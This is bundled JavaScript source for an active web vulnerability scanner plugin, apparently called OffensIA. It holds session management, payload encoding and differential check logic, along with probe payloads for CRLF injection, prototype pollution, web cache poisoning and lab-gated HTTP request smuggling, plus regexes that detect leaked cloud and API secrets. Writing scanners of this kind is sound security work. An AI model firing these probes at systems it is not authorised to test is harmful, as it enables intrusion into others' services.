  const sessionId = createPrefixedRandomId("ascan-");
  scannerStore.addSession({
    id: sessionId,
    status: "running",
    config,
    requestIDs,
    discoveredTargets: 0,
    findings: [],
    checksTotal: allChecks.length * requestIDs.length,
    checksCompleted: 0,
    progress: [],
    requestLogs: [],
    requestsTotal: 0,
    startedAt: Date.now()
  });
  scannerStore.addRunnable(sessionId, runnable);
  runnable.on("scan:request-log", (entry) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    const index = session.requestLogs.findIndex((item) => item.id === entry.id);
    if (index >= 0) session.requestLogs[index] = entry;
    else {
      session.requestLogs.push(entry);
      session.requestsTotal += 1;
      if (session.requestLogs.length > 200) session.requestLogs.shift();
    }
  });
  runnable.on("scan:target-discovered", ({ checksTotal }) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    session.discoveredTargets = (session.discoveredTargets ?? 0) + 1;
    session.checksTotal += checksTotal;
  });
  runnable.on("scan:check-started", ({ checkID, targetRequestID }) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    session.progress.push({
      checkID,
      targetRequestID,
      status: "running",
      findings: 0,
      requestsSent: 0
    });
  });
  runnable.on("scan:check-progress", ({ checkID, targetRequestID, stepName, requestsSent }) => {
    const session = scannerStore.getSession(sessionId);
    const entry = session?.progress.find(
      (p) => p.checkID === checkID && p.targetRequestID === targetRequestID && p.status === "running"
    );
    if (entry) {
      entry.stepName = stepName;
      entry.requestsSent = requestsSent;
    }
  });
  runnable.on("scan:check-skipped", () => {
    const session = scannerStore.getSession(sessionId);
    if (session) session.checksCompleted += 1;
  });
  runnable.on("scan:check-finished", ({ checkID, targetRequestID }) => {
    const completion = checksStore.getMetadata().find((check) => check.id === checkID)?.completionCoverage;
    CoverageStore.get().recordCompletion(checkID, targetRequestID, completion);
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    const entry = session.progress.find(
      (p) => p.checkID === checkID && p.targetRequestID === targetRequestID
    );
    if (entry) entry.status = "completed";
    session.checksCompleted += 1;
  });
  runnable.on("scan:check-failed", ({ checkID, targetRequestID, errorMessage }) => {
    CoverageStore.get().recordFailure(checkID, targetRequestID);
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    const entry = session.progress.find(
      (p) => p.checkID === checkID && p.targetRequestID === targetRequestID
    );
    if (entry) {
      entry.status = "failed";
      entry.errorMessage = errorMessage;
    } else session.progress.push({ checkID, targetRequestID, status: "failed", findings: 0, errorMessage });
    session.checksCompleted += 1;
  });
  runnable.on("scan:finding", async ({ finding, checkID, targetRequestID }) => {
    CoverageStore.get().recordFinding(checkID, targetRequestID, finding.validationStatus);
    const session = scannerStore.getSession(sessionId);
    if (session) {
      session.findings.push(finding);
      const entry = session.progress.find(
        (p) => p.checkID === checkID && p.targetRequestID === targetRequestID
      );
      if (entry) entry.findings += 1;
    }
    const reqResp = await sdk.requests.get(finding.correlation.requestID);
    if (!reqResp) return;
    const stored = {
      id: createPrefixedRandomId("find-"),
      name: finding.name,
      description: finding.description,
      severity: finding.severity,
      validationStatus: validationStatusFor(finding),
      checkID,
      sessionID: sessionId,
      requestID: finding.correlation.requestID,
      host: reqResp.request.getHost(),
      path: reqResp.request.getPath(),
      detectedAt: Date.now()
    };
    const isNew = findingsStore.add(stored);
    if (!isNew) return;
    const wrappedDescription = `Severity: \`${finding.severity.toUpperCase()}\`. Validation: \`${stored.validationStatus}\`. Check: \`${checkID}\`.

${finding.description}`;
    sdk.findings.create({
      reporter: "OffensIA Scanner: Active",
      request: reqResp.request,
      title: finding.name,
      description: wrappedDescription
    });
  });
  void runnable.run(requestIDs).then((result4) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    if (session.status === "stopping") {
      session.status = "cancelled";
      session.finishedAt = Date.now();
      return;
    }
    switch (result4.kind) {
      case "Finished":
        session.status = "completed";
        session.finishedAt = Date.now();
        break;
      case "Interrupted":
        session.status = result4.reason === "RequestLimit" ? "completed" : "cancelled";
        session.interruptReason = result4.reason;
        if (result4.reason === "RequestLimit") session.error = "Limite de requests atingido";
        session.finishedAt = Date.now();
        break;
      case "Error":
        session.status = "failed";
        session.error = result4.error;
        session.finishedAt = Date.now();
        sdk.console.error(`OffensIA scan ${sessionId} failed: ${result4.error}`);
        break;
    }
  }).catch((error) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    session.status = "failed";
    session.error = error instanceof Error ? error.message : String(error);
    session.finishedAt = Date.now();
    sdk.console.error(`OffensIA scan ${sessionId} failed: ${session.error}`);
  });
  return sessionId;
}
async function apiCancelScanSession(_sdk, id) {
  const store = ScannerStore.get();
  const session = store.getSession(id);
  if (!session || session.status !== "running" && session.status !== "paused") return;
  session.status = "stopping";
  const runnable = store.getRunnable(id);
  await runnable?.cancel("Cancelled");
}
function apiPauseScanSession(_sdk, id) {
  const store = ScannerStore.get();
  const session = store.getSession(id);
  if (!session || session.status !== "running") return;
  store.getRunnable(id)?.pause();
  session.status = "paused";
}
function apiResumeScanSession(_sdk, id) {
  const store = ScannerStore.get();
  const session = store.getSession(id);
  if (!session || session.status !== "paused") return;
  store.getRunnable(id)?.resume();
  session.status = "running";
}
async function apiDeleteScanSession(_sdk, id) {
  const store = ScannerStore.get();
  const session = store.getSession(id);
  if (!session) return;
  if (session.status === "running" || session.status === "paused" || session.status === "stopping") {
    await store.getRunnable(id)?.cancel("Cancelled");
  }
  store.deleteSession(id);
}

// packages/backend/src/utils/parameters.ts
function extractParameters2(context) {
  return extractParameters(context.target.request);
}
function hasParameters(target) {
  return createTargetAccessor(target).hasParameters();
}

// packages/backend/src/utils/key.ts
var keyStrategy = () => {
  const parts = [];
  const add = (part) => {
    parts.push(part);
    return builder;
  };
  const builder = {
    withHost: () => add((ctx) => ctx.request.getHost().toLowerCase()),
    withPort: () => add((ctx) => String(ctx.request.getPort())),
    withPath: () => add((ctx) => ctx.request.getPath()),
    withBasePath: () => add((ctx) => ctx.request.getPath().split("/").slice(0, -1).join("/")),
    withMethod: () => add((ctx) => ctx.request.getMethod().toUpperCase()),
    withQuery: () => add((ctx) => ctx.request.getQuery()),
    withQueryKeys: () => add(
      (ctx) => Array.from(new URLSearchParams(ctx.request.getQuery()).keys()).sort().join(",")
    ),
    build: () => (ctx) => parts.map((fn) => fn(ctx)).join("::")
  };
  return builder;
};

// packages/backend/src/evidence/baseline.ts
function normalizeBody(body, dynamicPatterns = []) {
  let normalized = body;
  normalized = normalized.replace(/\b\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:Z|[+-]\d{2}:?\d{2})\b/gi, "<dynamic>");
  normalized = normalized.replace(/\b[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\b/gi, "<dynamic>");
  normalized = normalized.replace(/("request(?:_)?id"\s*:\s*")[^"]+(")/gi, "$1<dynamic>$2");
  normalized = normalized.replace(/\b(createdAt|updatedAt|timestamp)=<dynamic>/gi, "$1=<dynamic>");
  normalized = normalized.replace(/\b(createdAt|updatedAt|timestamp)=\d{4}-\d{2}-\d{2}T[^ ]+/gi, "$1=<dynamic>");
  for (const pattern of dynamicPatterns) normalized = normalized.replace(pattern, "<dynamic>");
  return normalized;
}

// packages/backend/src/utils/bytes.ts
var hasAtob = typeof atob === "function";
var hasBtoa = typeof btoa === "function";
function binaryStringToBytes(bin) {
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i) & 255;
  return out;
}
function bytesToBinaryString(bytes) {
  let bin = "";
  for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
  return bin;
}
var B64_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
function manualBytesToBase64(bytes) {
  let out = "";
  for (let i = 0; i < bytes.length; i += 3) {
    const b0 = bytes[i];
    const b1 = i + 1 < bytes.length ? bytes[i + 1] : 0;
    const b2 = i + 2 < bytes.length ? bytes[i + 2] : 0;
    out += B64_ALPHABET[b0 >> 2];
    out += B64_ALPHABET[(b0 & 3) << 4 | b1 >> 4];
    out += i + 1 < bytes.length ? B64_ALPHABET[(b1 & 15) << 2 | b2 >> 6] : "=";
    out += i + 2 < bytes.length ? B64_ALPHABET[b2 & 63] : "=";
  }
  return out;
}
function manualBase64ToBytes(b64) {
  const clean = b64.replace(/[^A-Za-z0-9+/]/g, "");
  const out = [];
  for (let i = 0; i < clean.length; i += 4) {
    const c0 = B64_ALPHABET.indexOf(clean[i]);
    const c1 = B64_ALPHABET.indexOf(clean[i + 1]);
    const c2 = i + 2 < clean.length ? B64_ALPHABET.indexOf(clean[i + 2]) : -1;
    const c3 = i + 3 < clean.length ? B64_ALPHABET.indexOf(clean[i + 3]) : -1;
    out.push(c0 << 2 | c1 >> 4);
    if (c2 >= 0) out.push((c1 & 15) << 4 | c2 >> 2);
    if (c3 >= 0) out.push((c2 & 3) << 6 | c3);
  }
  return Uint8Array.from(out);
}
function bytesToBase64(bytes) {
  return hasBtoa ? btoa(bytesToBinaryString(bytes)) : manualBytesToBase64(bytes);
}
function base64ToBytes(b64) {
  const normalized = b64.replace(/\s+/g, "");
  return hasAtob ? binaryStringToBytes(atob(normalized)) : manualBase64ToBytes(normalized);
}
function bytesToBase64Url(bytes) {
  return bytesToBase64(bytes).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
}
function base64UrlToBytes(value) {
  const b64 = value.replace(/-/g, "+").replace(/_/g, "/");
  const padded = b64.padEnd(Math.ceil(b64.length / 4) * 4, "=");
  return base64ToBytes(padded);
}
function bytesToHex(bytes) {
  let out = "";
  for (let i = 0; i < bytes.length; i++) out += bytes[i].toString(16).padStart(2, "0");
  return out;
}
function utf8ToBytes(value) {
  if (typeof TextEncoder === "function") return new TextEncoder().encode(value);
  const escaped = encodeURIComponent(value);
  const out = [];
  for (let i = 0; i < escaped.length; i++) {
    if (escaped[i] === "%") {
      out.push(parseInt(escaped.substr(i + 1, 2), 16));
      i += 2;
    } else {
      out.push(escaped.charCodeAt(i));
    }
  }
  return Uint8Array.from(out);
}
function bytesToUtf8(bytes) {
  if (typeof TextDecoder === "function") return new TextDecoder().decode(bytes);
  let escaped = "";
  for (let i = 0; i < bytes.length; i++) escaped += `%${bytes[i].toString(16).padStart(2, "0")}`;
  return decodeURIComponent(escaped);
}
function utf8ToBase64(value) {
  return bytesToBase64(utf8ToBytes(value));
}
function latin1ToBytes(value) {
  const out = new Uint8Array(value.length);
  for (let i = 0; i < value.length; i++) out[i] = value.charCodeAt(i) & 255;
  return out;
}
function concatBytes(parts) {
  let length = 0;
  for (const part of parts) length += part.length;
  const out = new Uint8Array(length);
  let offset = 0;
  for (const part of parts) {
    out.set(part, offset);
    offset += part.length;
  }
  return out;
}
function indexOfBytes(haystack, needle) {
  if (needle.length === 0) return 0;
  outer: for (let index = 0; index <= haystack.length - needle.length; index++) {
    for (let offset = 0; offset < needle.length; offset++) {
      if (haystack[index + offset] !== needle[offset]) continue outer;
    }
    return index;
  }
  return -1;
}

// packages/backend/src/utils/crypto-lite.ts
function randomHex(nBytes) {
  const bytes = new Uint8Array(nBytes);
  const webcrypto = globalThis.crypto;
  if (webcrypto?.getRandomValues) {
    webcrypto.getRandomValues(bytes);
  } else {
    for (let i = 0; i < nBytes; i++) bytes[i] = Math.floor(Math.random() * 256);
  }
  return bytesToHex(bytes);
}
var K = new Uint32Array([
  1116352408,
  1899447441,
  3049323471,
  3921009573,
  961987163,
  1508970993,
  2453635748,
  2870763221,
  3624381080,
  310598401,
  607225278,
  1426881987,
  1925078388,
  2162078206,
  2614888103,
  3248222580,
  3835390401,
  4022224774,
  264347078,
  604807628,
  770255983,
  1249150122,
  1555081692,
  1996064986,
  2554220882,
  2821834349,
  2952996808,
  3210313671,
  3336571891,
  3584528711,
  113926993,
  338241895,
  666307205,
  773529912,
  1294757372,
  1396182291,
  1695183700,
  1986661051,
  2177026350,
  2456956037,
  2730485921,
  2820302411,
  3259730800,
  3345764771,
  3516065817,
  3600352804,
  4094571909,
  275423344,
  430227734,
  506948616,
  659060556,
  883997877,
  958139571,
  1322822218,
  1537002063,
  1747873779,
  1955562222,
  2024104815,
  2227730452,
  2361852424,
  2428436474,
  2756734187,
  3204031479,
  3329325298
]);

// packages/backend/src/evidence/sanitize.ts
function newMarker(prefix) {
  const normalized = prefix.toLowerCase().replace(/[^a-z0-9-]/g, "-").replace(/-+/g, "-").replace(/^-|-$/g, "") || "probe";
  return `${normalized}-${randomHex(6)}`;
}

// packages/backend/src/payloads/generate.ts
var ENCODINGS = ["raw", "url", "double-url", "base64"];
function hash(value) {
  let result4 = 2166136261;
  for (let index = 0; index < value.length; index++) {
    result4 ^= value.charCodeAt(index);
    result4 = Math.imul(result4, 16777619);
  }
  return (result4 >>> 0).toString(16).padStart(8, "0");
}
function encode(value, encoding) {
  if (encoding === "url") return encodeURIComponent(value);
  if (encoding === "double-url") return encodeURIComponent(encodeURIComponent(value));
  if (encoding === "base64") return utf8ToBase64(value);
  return value;
}
function generateVariants(family, context, cap) {
  if (cap <= 0) return [];
  const variants = [];
  const methods = context.methods ?? ["GET"];
  const contentTypes = context.contentTypes ?? ["application/json"];
  const channels = context.channels ?? ["http"];
  const identities = context.identities ?? ["default"];
  for (const baseValue of family.baseValues) {
    for (const encoding of ENCODINGS) {
      const value = encode(baseValue, encoding);
      for (const method of methods) {
        for (const contentType of contentTypes) {
          for (const channel of channels) {
            for (const identity of identities) {
              const identityKey = `${family.id}|${baseValue}|${encoding}|${method}|${contentType}|${channel}|${identity}`;
              variants.push({
                id: hash(identityKey),
                family: family.id,
                value,
                encoding,
                method,
                contentType,
                channel,
                identity,
                risk: family.risk,
                oracle: family.oracle,
                negativeControl: family.negativeControl,
                maxRequests: family.maxRequests
              });
            }
          }
        }
      }
    }
  }
  variants.sort((left, right) => hash(`${context.seed}|${left.id}`).localeCompare(hash(`${context.seed}|${right.id}`)));
  return variants.slice(0, cap);
}

// packages/backend/src/checks/_shared/differential.ts
function createDifferentialCheck(config) {
  return defineCheck(({ step }) => {
    step("findParameters", (state, context) => {
      const params = extractParameters2(context);
      if (params.length === 0) return done({ state });
      const generated = config.family ? generateVariants(
        config.family,
        { seed: context.config.motor?.seed ?? "offensia" },
        Math.min(context.config.motor?.maxVariantsPerFamily ?? config.family.maxRequests, config.family.maxRequests)
      ).map((variant) => variant.value) : [];
      return continueWith({
        nextStep: "measureBaseline",
        state: { ...state, params, payloads: [...config.payloads, ...generated], currentParamIndex: 0, currentPayloadIndex: 0, baselineBody: "", baselineTime: 0 }
      });
    });
    step("measureBaseline", async (state, context) => {
      const param = state.params[state.currentParamIndex];
      if (!param) return done({ state });
      const startedAt = Date.now();
      const { response } = await context.sdk.requests.send(param.inject(param.value));
      const baselineTime = Date.now() - startedAt;
      const baselineBody = normalizeBody(response?.getBody()?.toText() ?? "");
      return continueWith({
        nextStep: "testPayloads",
        state: { ...state, baselineBody, baselineTime, currentPayloadIndex: 0 }
      });
    });
    step("testPayloads", async (state, context) => {
      const param = state.params[state.currentParamIndex];
      if (!param) return done({ state });
      if (state.currentPayloadIndex >= state.payloads.length) {
        const nextParamIndex = state.currentParamIndex + 1;
        if (nextParamIndex >= state.params.length) return done({ state });
        return continueWith({
          nextStep: "measureBaseline",
          state: { ...state, currentParamIndex: nextParamIndex, currentPayloadIndex: 0 }
        });
      }
      const marker = newMarker(config.id);
      const payload = state.payloads[state.currentPayloadIndex].replaceAll("\xA7MARK", marker);
      const startedAt = Date.now();
      const { request, response } = await context.sdk.requests.send(param.inject(payload));
      const timeDelta = Date.now() - startedAt - state.baselineTime;
      const body = response?.getBody()?.toText() ?? "";
      const finding = config.evaluate?.({
        context,
        param,
        payload,
        baselineBody: state.baselineBody,
        body: normalizeBody(body),
        requestID: request.getId(),
        status: response?.getCode(),
        getHeader: (name) => response?.getHeader(name),
        timeDelta,
        marker
      });
      if (config.verify) {
        return continueWith({
          nextStep: "verify",
          state: { ...state, marker, candidate: finding }
        });
      }
      if (finding) return done({ findings: [finding], state });
      return continueWith({
        nextStep: "testPayloads",
        state: { ...state, currentPayloadIndex: state.currentPayloadIndex + 1 }
      });
    });
    step("verify", async (state, context) => {
      if (!config.verify) return done({ state });
      const param = state.params[state.currentParamIndex];
      if (!param) return done({ state });
      const { request, response } = await context.sdk.requests.send(param.inject(param.value));
      const finding = config.verify({
        context,
        param,
        payload: state.payloads[state.currentPayloadIndex] ?? "",
        baselineBody: state.baselineBody,
        body: normalizeBody(response?.getBody()?.toText() ?? ""),
        requestID: request.getId(),
        status: response?.getCode(),
        getHeader: (name) => response?.getHeader(name),
        timeDelta: 0,
        marker: state.marker
      });
      return done({ findings: finding ? [finding] : void 0, state });
    });
    return {
      metadata: {
        id: config.id,
        name: config.name,
        description: config.description,
        type: "active",
        tags: config.tags,
        severities: config.severities,
        aggressivity: { minRequests: 1, maxRequests: config.payloads.length + (config.family?.maxRequests ?? 0) + 1 }
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
      initState: () => ({ params: [], payloads: config.payloads, currentParamIndex: 0, currentPayloadIndex: 0, baselineBody: "", baselineTime: 0, marker: "" }),
      when: config.when ?? ((target) => hasParameters(target))
    };
  });
}

// packages/backend/src/checks/_shared/header-check.ts
function createHeaderDifferentialCheck(config) {
  return defineCheck(({ step }) => {
    step("baseline", async (state, context) => {
      const { response } = await context.sdk.requests.send(context.target.request.toSpec());
      return continueWith({
        nextStep: "probe",
        state: {
          ...state,
          baselineBody: normalizeBody(response?.getBody()?.toText() ?? ""),
          status: response?.getCode(),
          getHeader: (name) => response?.getHeader(name),
          marker: newMarker(config.id)
        }
      });
    });
    step("probe", async (state, context) => {
      const spec = context.target.request.toSpec();
      for (const [name, value] of Object.entries(config.headers)) spec.setHeader(name, value.replaceAll("\xA7MARK", state.marker));
      if (config.path) spec.setPath(config.path.replaceAll("\xA7MARK", state.marker));
      const { response } = await context.sdk.requests.send(spec);
      return continueWith({
        nextStep: "clean",
        state: {
          ...state,
          probeBody: normalizeBody(response?.getBody()?.toText() ?? ""),
          status: response?.getCode(),
          getHeader: (name) => response?.getHeader(name)
        }
      });
    });
    step("clean", async (state, context) => {
      const { response } = await context.sdk.requests.send(context.target.request.toSpec());
      const finding = config.evaluate({
        context,
        baselineBody: state.baselineBody,
        probeBody: state.probeBody,
        cleanBody: normalizeBody(response?.getBody()?.toText() ?? ""),
        requestID: context.target.request.getId(),
        status: response?.getCode(),
        getHeader: (name) => response?.getHeader(name),
        marker: state.marker
      });
      return done({ findings: finding ? [finding] : void 0, state });
    });
    return {
      metadata: {
        id: config.id,
        name: config.name,
        description: config.description,
        type: "active",
        tags: config.tags,
        severities: config.severities,
        aggressivity: { minRequests: 3, maxRequests: 3 }
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
      initState: () => ({ baselineBody: "", probeBody: "", getHeader: () => void 0, marker: "" })
    };
  });
}

// packages/backend/src/services/protocol/raw-http.ts
var RawHttpClient = class {
  constructor(config, allowedHosts) {
    this.config = config;
    this.allowedHosts = allowedHosts;
  }
  async sendRaw(_input) {
    void this.config;
    void this.allowedHosts;
    throw new Error("Raw TCP sockets are not available in the Caido sandbox runtime");
  }
};

// packages/backend/src/checks/tags.ts
var Tags = {
  ATTACK_SURFACE: "attack-surface",
  CLICKJACKING: "clickjacking",
  COMMAND_EXECUTION: "command-execution",
  COOKIES: "cookies",
  CORS: "cors",
  CRLF: "crlf",
  CRYPTOGRAPHY: "cryptography",
  CSP: "csp",
  CSRF: "csrf",
  CSS_INJECTION: "css-injection",
  DEBUG: "debug",
  DESERIALIZATION: "deserialization",
  ENFORCEMENT: "enforcement",
  ERROR_HANDLING: "error-handling",
  FILE_UPLOAD: "file-upload",
  FORM_ACTION: "form-action",
  FORM_HIJACKING: "form-hijacking",
  FRAME_ANCESTORS: "frame-ancestors",
  GRAPHQL: "graphql",
  HASH: "hash",
  HOST_HEADER: "host-header",
  HTTPONLY: "httponly",
  HTTP_SMUGGLING: "http-smuggling",
  IDOR: "idor",
  INFORMATION_DISCLOSURE: "information-disclosure",
  INFRASTRUCTURE: "infrastructure",
  INJECTION: "injection",
  INPUT_VALIDATION: "input-validation",
  JWT: "jwt",
  LDAP: "ldap",
  LOG4J: "log4j",
  MASS_ASSIGNMENT: "mass-assignment",
  NOSQL: "nosql",
  OPEN_REDIRECT: "open-redirect",
  PARAMETER_POLLUTION: "parameter-pollution",
  PASSWORD: "password",
  PROTOTYPE_POLLUTION: "prototype-pollution",
  RCE: "rce",
  REDIRECT: "redirect",
  REPORT_ONLY: "report-only",
  SCRIPT_SRC: "script-src",
  SECURE: "secure",
  SECURITY_HEADERS: "security-headers",
  SENSITIVE_DATA: "sensitive-data",
  SQLI: "sqli",
  SSRF: "ssrf",
  SSTI: "ssti",
  STYLE_SRC: "style-src",
  SUPPLY_CHAIN: "supply-chain",
  SYNTAX: "syntax",
  TEMPLATE: "template",
  TLS: "tls",
  UI_REDRESSING: "ui-redressing",
  VALIDATION: "validation",
  WEB_CACHE: "web-cache",
  XSS: "xss",
  XXE: "xxe",
  X_FRAME_OPTIONS: "x-frame-options",
  CLOUD: "cloud",
  JAVASCRIPT: "javascript",
  CICD: "cicd",
  SECRET: "secret",
  FRAMEWORK: "framework",
  API: "api",
  AUTH: "auth",
  EMAIL: "email",
  MIXED_CONTENT: "mixed-content",
  PII: "pii",
  RATE_LIMIT: "rate-limit",
  SESSION: "session",
  SSI: "ssi",
  XPATH: "xpath",
  ACCESS_CONTROL: "access-control",
  DIRECTORY_LISTING: "directory-listing",
  SUBDOMAIN_TAKEOVER: "subdomain-takeover",
  EOL: "end-of-life",
  OUTDATED_COMPONENT: "outdated-component",
  MEMORY_CORRUPTION: "memory-corruption",
  RECON: "recon"
};

// packages/backend/src/checks/_definitions/intermediary.ts
function result(input, name, description, severity, validationStatus) {
  return { name, description, severity, validationStatus, correlation: { requestID: input.requestID, locations: [] } };
}
var cachePoisoning = createHeaderDifferentialCheck({
  id: "cache-poisoning",
  name: "Web Cache Poisoning and Deception",
  description: "Requires a poisoned response in a clean request after a cache hit",
  tags: [Tags.WEB_CACHE],
  severities: [Severity.HIGH],
  headers: { "X-Forwarded-Host": "\xA7MARK" },
  path: "/cache/\xA7MARK.css",
  evaluate: (input) => input.cleanBody.includes("poisoned") && input.cleanBody === input.probeBody && (input.getHeader("X-Cache")?.join(" ").toLowerCase().includes("hit") ?? false) ? result(input, "Web cache poisoning confirmed", "The clean request received the poisoned response after a cache hit. Cache buster is required in production.", Severity.HIGH, "validated") : void 0
});
var crlfInjection = createDifferentialCheck({
  id: "crlf-injection",
  name: "CRLF and Response Header Injection",
  description: "Requires a new raw response header instead of reflected input",
  tags: [Tags.CRLF],
  severities: [Severity.HIGH],
  payloads: ["%0d%0aX-Injected:\xA7MARK"],
  evaluate: (input) => (input.getHeader("X-Injected")?.length ?? 0) > 0 ? result(input, "CRLF response header injection", `The response contains a new X-Injected header.`, Severity.HIGH, "validated") : void 0
});
var prototypePollution = createDifferentialCheck({
  id: "prototype-pollution",
  name: "Prototype Pollution",
  description: "Requires a ghost property or safe gadget after the probe",
  tags: [Tags.PROTOTYPE_POLLUTION],
  severities: [Severity.HIGH],
  payloads: ['{"__proto__":{"polluted":true}}'],
  verify: (input) => input.body.includes('"polluted":true') && !input.baselineBody.includes('"polluted":true') ? result(input, "Prototype pollution confirmed", "A property that was not present in the baseline appeared after the probe.", Severity.HIGH, "validated") : void 0
});
function desyncOracle(input) {
  return input.lab && input.baseline !== input.ambiguous && input.ambiguous.includes("SMUGGLED");
}
var httpSmuggling = defineCheck(({ step }) => {
  step("rawDesync", async (state, context) => {
    if (!context.config.motor?.lab.enabled || !context.config.motor.lab.allowRawDesync) return done({ state });
    const client = new RawHttpClient(context.config.motor.lab, [context.target.request.getHost()]);
    const host = context.target.request.getHost();
    const port = context.target.request.getPort();
    const tls = context.target.request.getTls();
    const baseline = await client.sendRaw({
      host,
      port,
      tls,
      timeoutMs: 2e3,
      bytes: utf8ToBytes(`GET / HTTP/1.1\r
Host: ${host}\r
Content-Length: 0\r
\r
`)
    });
    const ambiguous = await client.sendRaw({
      host,
      port,
      tls,
      timeoutMs: 2e3,
      bytes: utf8ToBytes(`POST / HTTP/1.1\r
Host: ${host}\r
Content-Length: 4\r
Transfer-Encoding: chunked\r
\r
1\r
Z\r
Q`)
    });
    const finding = desyncOracle({ baseline: bytesToUtf8(baseline), ambiguous: bytesToUtf8(ambiguous), lab: true }) ? result({ requestID: context.target.request.getId() }, "HTTP request smuggling parser differential", "Front-end and back-end responses differ for the ambiguous request in lab.", Severity.CRITICAL, "validated") : void 0;
    return done({ findings: finding ? [finding] : void 0, state: { response: bytesToUtf8(ambiguous) } });
  });
  return {
    metadata: {
      id: "http-smuggling",
      name: "HTTP Request Smuggling / Desync",
      description: "Detects parser differentials using exact raw HTTP only in lab",
      type: "active",
      tags: [Tags.HTTP_SMUGGLING],
      severities: [Severity.CRITICAL],
      aggressivity: { minRequests: 2, maxRequests: 2 },
      requiredCapabilities: ["raw-socket", "lab"]
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({ response: "" })
  };
});

// packages/backend/src/checks/sensitive-discoverer/index.ts
function entropy(value) {
  const counts = /* @__PURE__ */ new Map();
  for (const char of value) counts.set(char, (counts.get(char) ?? 0) + 1);
  let result4 = 0;
  for (const count of counts.values()) {
    const probability = count / value.length;
    result4 -= probability * Math.log2(probability);
  }
  return result4;
}
function plausibleGenericSecret(match) {
  const value = /[:=]\s*['"]?([A-Za-z0-9_\-!@#$%+/=]{12,})/.exec(match)?.[1];
  if (!value || /example|sample|placeholder|dummy|changeme|your[_-]?key|^x+$|^0+$/i.test(value)) return false;
  return entropy(value) >= 3.5;
}
function validIPv4(match) {
  return match.split(".").every((part) => Number(part) <= 255);
}
function validIBAN(match) {
  const compact = match.replace(/\s/g, "").toUpperCase();
  if (!/^[A-Z]{2}\d{2}[A-Z0-9]{11,30}$/.test(compact)) return false;
  const rearranged = compact.slice(4) + compact.slice(0, 4);
  let remainder = 0;
  for (const char of rearranged) {
    const digits = /[A-Z]/.test(char) ? String(char.charCodeAt(0) - 55) : char;
    for (const digit of digits) remainder = (remainder * 10 + Number(digit)) % 97;
  }
  return remainder === 1;
}
function luhn(num) {
  const digits = num.replace(/\D/g, "");
  if (digits.length < 13 || digits.length > 19) return false;
  let sum = 0;
  let alt = false;
  for (let i = digits.length - 1; i >= 0; i--) {
    let d = parseInt(digits[i], 10);
    if (alt) {
      d *= 2;
      if (d > 9) d -= 9;
    }
    sum += d;
    alt = !alt;
  }
  return sum % 10 === 0;
}
function validCPF(raw) {
  const c = raw.replace(/\D/g, "");
  if (c.length !== 11 || /^(\d)\1{10}$/.test(c)) return false;
  const calc = (len) => {
    let s = 0;
    for (let i = 0; i < len; i++) s += parseInt(c[i], 10) * (len + 1 - i);
    const r = s * 10 % 11;
    return r === 10 ? 0 : r;
  };
  return calc(9) === parseInt(c[9], 10) && calc(10) === parseInt(c[10], 10);
}
function validCNPJ(raw) {
  const c = raw.replace(/\D/g, "");
  if (c.length !== 14 || /^(\d)\1{13}$/.test(c)) return false;
  const calc = (len) => {
    const w = len === 12 ? [5, 4, 3, 2, 9, 8, 7, 6, 5, 4, 3, 2] : [6, 5, 4, 3, 2, 9, 8, 7, 6, 5, 4, 3, 2];
    let s = 0;
    for (let i = 0; i < len; i++) s += parseInt(c[i], 10) * w[i];
    const r = s % 11;
    return r < 2 ? 0 : 11 - r;
  };
  return calc(12) === parseInt(c[12], 10) && calc(13) === parseInt(c[13], 10);
}
var RULES = [
  // ---- Secrets / keys / tokens
  { id: "aws-access-key", name: "AWS Access Key ID", re: /\b(?:AKIA|ASIA)[0-9A-Z]{16}\b/, severity: Severity.LOW, validate: (match) => !/EXAMPLE$/i.test(match), keywords: ["AKIA", "ASIA"] },
  { id: "aws-secret", name: "AWS Secret Access Key", re: /aws_secret_access_key\s*[=:]\s*['"]?[A-Za-z0-9/+]{40}/i, severity: Severity.HIGH },
  { id: "google-api-key", name: "Google API Key", re: /AIza[0-9A-Za-z_\-]{35}/, severity: Severity.HIGH },
  { id: "gcp-sa", name: "GCP Service Account JSON", re: /"type"\s*:\s*"service_account"/, severity: Severity.HIGH },
  { id: "github-token", name: "GitHub Token", re: /gh[pousr]_[0-9A-Za-z]{36,}/, severity: Severity.HIGH },
  { id: "github-fine-grained", name: "GitHub fine-grained token", re: /github_pat_[0-9A-Za-z_]{40,}/, severity: Severity.HIGH, keywords: ["github_pat_"] },
  { id: "gitlab-pat", name: "GitLab PAT", re: /glpat-[0-9A-Za-z_\-]{20}/, severity: Severity.HIGH },
  { id: "slack-token", name: "Slack Token", re: /xox[baprs]-[0-9A-Za-z\-]{10,}/, severity: Severity.HIGH },
  { id: "slack-webhook", name: "Slack webhook", re: /https:\/\/hooks\.slack\.com\/services\/[A-Za-z0-9/_-]{20,}/, severity: Severity.HIGH, keywords: ["hooks.slack.com/services/"] },
  { id: "discord-webhook", name: "Discord webhook", re: /https:\/\/(?:discord(?:app)?\.com)\/api\/webhooks\/\d{17,20}\/[A-Za-z0-9_-]{40,}/, severity: Severity.HIGH, keywords: ["/api/webhooks/"] },
  { id: "pypi-token", name: "PyPI API token", re: /pypi-[A-Za-z0-9_-]{32,128}/, severity: Severity.HIGH, keywords: ["pypi-"] },
  { id: "stripe-key", name: "Stripe Live Key", re: /(?:sk|rk)_live_[0-9A-Za-z]{24,}/, severity: Severity.CRITICAL },
